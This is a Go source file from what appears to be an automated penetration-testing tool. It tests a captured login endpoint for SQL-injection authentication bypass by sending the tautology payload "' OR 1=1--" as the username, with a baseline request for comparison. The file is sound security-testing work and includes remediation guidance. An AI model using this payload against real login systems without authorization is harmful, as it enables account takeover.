package checks

import (
	"context"
	"errors"
	"regexp"

	"github.com/lamcao/aipentest/internal/browserrecon"
	"github.com/lamcao/aipentest/internal/finding"
	"github.com/lamcao/aipentest/internal/httpengine"
	"github.com/lamcao/aipentest/internal/llm"
)

// LoginSQLiCheckID is the CheckID carried by a deterministic login SQL-injection
// auth-bypass plan item. The check is destructive-capable (it POSTs to the auth
// endpoint), so the item is mutating and reaches execution only via an approved,
// allow_destructive-gated plan item — never the --all-safe sweep.
const LoginSQLiCheckID = "login-sqli"

// sqliBypassPayload is a tautology that, concatenated unescaped into a login
// lookup, makes the WHERE clause always true: `email=' OR 1=1--` authenticates as
// the first row. Against a parameterised query it is just an invalid username and
// MUST NOT authenticate.
const sqliBypassPayload = "' OR 1=1--"

// jwtInBodyRe matches a JWT anywhere in a response body. The two "eyJ..."
// segments (base64url of a JSON "{...}" header and payload) are the strong
// markers; the signature segment may be long (signed) or empty (alg:none), so it
// is matched loosely.
var jwtInBodyRe = regexp.MustCompile(`eyJ[A-Za-z0-9_-]{4,}\.eyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*`)

// loginSucceeded reports whether ev is a successful authentication: a 2xx response
// carrying a JWT — the session token a login endpoint hands back on success.
func loginSucceeded(ev finding.Evidence) bool {
	s := ev.Response.Status
	return s >= 200 && s < 300 && jwtInBodyRe.MatchString(ev.Response.Body)
}

// CheckLoginSQLiBypass tests a captured login POST for a SQL-injection
// authentication bypass. It replays the login twice, anonymously, reusing the
// captured body shape:
//
//   - baseline: a well-formed but NON-EXISTENT credential, which must fail. If it
//     authenticates, the endpoint is not a clean oracle (it authenticates anyone,
//     or always returns a token), so no finding is attributed to injection.
//   - injection: the username rewritten to a SQL tautology ('  OR 1=1--'). A
//     finding is raised ONLY when this authenticates (2xx + token) while the
//     baseline did not — an unambiguous bypass, never a false positive.
//
// Returns a zero Finding (empty Class) when there is no bypass or no clean oracle.
// The captured body carries the real password; it is used only to build the
// replay bodies locally and is never logged or placed in the finding.
func CheckLoginSQLiBypass(ctx context.Context, eng *httpengine.Engine, cap browserrecon.LoginRequest) (finding.Finding, error) {
	realUser := cap.SubmittedUser
	if realUser == "" || !bodyContainsUser(cap.Body, realUser) {
		// Without the submitted username we cannot rewrite the body robustly.
		return finding.Finding{}, nil
	}
	headers := replayHeaders(cap.Headers)
	if cap.ContentType != "" && mapValueCI(headers, "Content-Type") == "" {
		headers["Content-Type"] = cap.ContentType
	}
	method := cap.Method
	if method == "" {
		method = "POST"
	}
	send := func(user string) (finding.Evidence, error) {
		ev, err := eng.DoAnonymous(ctx, httpengine.Request{
			Method:  method,
			URL:     cap.URL,
			Headers: headers,
			Body:    rewriteBody(cap.Body, realUser, user),
		})
		// A 401 / login-redirect is the EXPECTED "not authenticated" outcome for a
		// login probe, which the engine surfaces as ErrAuthFailed — it is a signal,
		// not an error. Only a transport/scope/budget error is a real failure.
		if errors.Is(err, httpengine.ErrAuthFailed) {
			return ev, nil
		}
		return ev, err
	}

	baseEv, err := send(nonexistentUsername(realUser))
	if err != nil {
		return finding.Finding{}, err
	}
	if loginSucceeded(baseEv) {
		// A bogus credential authenticated: no clean oracle, so a token after the
		// injection cannot be attributed to SQLi. Conservative: no finding.
		return finding.Finding{}, nil
	}

	injEv, err := send(sqliBypassPayload)
	if err != nil {
		return finding.Finding{}, err
	}
	if !loginSucceeded(injEv) {
		return finding.Finding{}, nil
	}

	baseEv.Note = "well-formed but non-existent credential: authentication correctly failed"
	injEv.Note = "the same request with the username replaced by a SQL tautology authenticated successfully"
	return finding.Finding{
		Title:       "SQL injection authentication bypass on " + llm.RedactURL(cap.URL),
		Class:       "sql-injection",
		Severity:    "critical",
		Endpoint:    cap.URL,
		Consequence: "A SQL tautology in the username field authenticates with no valid credentials, so anyone can log in as any user (including an administrator).",
		Remediation: "Use parameterised queries / prepared statements for the login lookup; never concatenate user input into the SQL string.",
		Evidence:    []finding.Evidence{baseEv, injEv},
	}, nil
}
